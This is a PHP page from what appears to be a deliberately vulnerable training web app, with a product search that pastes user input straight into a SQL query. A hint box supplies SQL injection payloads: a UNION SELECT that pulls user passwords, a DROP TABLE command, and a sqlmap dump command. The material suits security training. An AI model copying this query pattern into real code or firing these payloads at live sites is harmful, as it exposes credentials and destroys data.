<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'SQL Injection POST';
include '../includes/header.php';
$results=[]; $query=''; $error='';
if($_SERVER['REQUEST_METHOD']==='POST'){
    $search=$_POST['search']??'';
    $query="SELECT id,name,price,description,category FROM products WHERE name LIKE '%$search%' OR description LIKE '%$search%'";
    $res=mysqli_query($conn,$query);
    if($res){ while($r=mysqli_fetch_assoc($res)) $results[]=$r; }
    else $error=mysqli_error($conn);
    siem_log($conn,'WARN','SQLI_POST',"SQLi POST search: $search",$query);
}
?>
<div class="container">
<div class="page-title">💉 SQL Injection — POST (Product Search)</div>
<div class="page-desc">ID: sqli-02 | CRITICAL — Search field is vulnerable to SQL Injection</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">🛒 Search Products</div>
  <form method="POST">
    <div class="form-group"><label>Search</label><input type="text" name="search" value="<?php echo htmlspecialchars($_POST['search']??''); ?>" placeholder="Search products..."></div>
    <button type="submit" class="btn btn-danger">🔍 Search</button>
  </form>
  <?php if($query): ?><div class="terminal" style="margin-top:10px;"><span style="color:#f85149;">SQL:</span> <?php echo htmlspecialchars($query); ?><?php if($error): ?><br><span style="color:#f85149;">Error: <?php echo htmlspecialchars($error); ?></span><?php endif; ?></div><?php endif; ?>
  <?php if(count($results)>0): ?>
  <table style="margin-top:10px;"><thead><tr><th>ID</th><th>Name</th><th>Price</th><th>Category</th></tr></thead><tbody>
  <?php foreach($results as $r): ?><tr><td><?php echo $r['id']; ?></td><td><?php echo htmlspecialchars($r['name']); ?></td><td>₹<?php echo $r['price']; ?></td><td><?php echo htmlspecialchars($r['category']); ?></td></tr><?php endforeach; ?>
  </tbody></table>
  <?php endif; ?>
</div>
<div class="card">
  <div class="card-title">💡 Payloads</div>
  <div class="hint-box hint-danger"><div class="hint-title">⚡ Attack</div>
  <code>%' UNION SELECT 1,username,password,email,role FROM users-- -</code><br>
  <code>%' AND 1=2 UNION SELECT 1,2,3,4,5-- -</code><br>
  <code>%'; DROP TABLE products-- -</code></div>
  <div class="hint-box hint-tip" style="margin-top:8px;"><div class="hint-title">sqlmap</div>
  Save request from Burp as req.txt then:<br>
  <code>sqlmap -r req.txt --dump --batch</code></div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
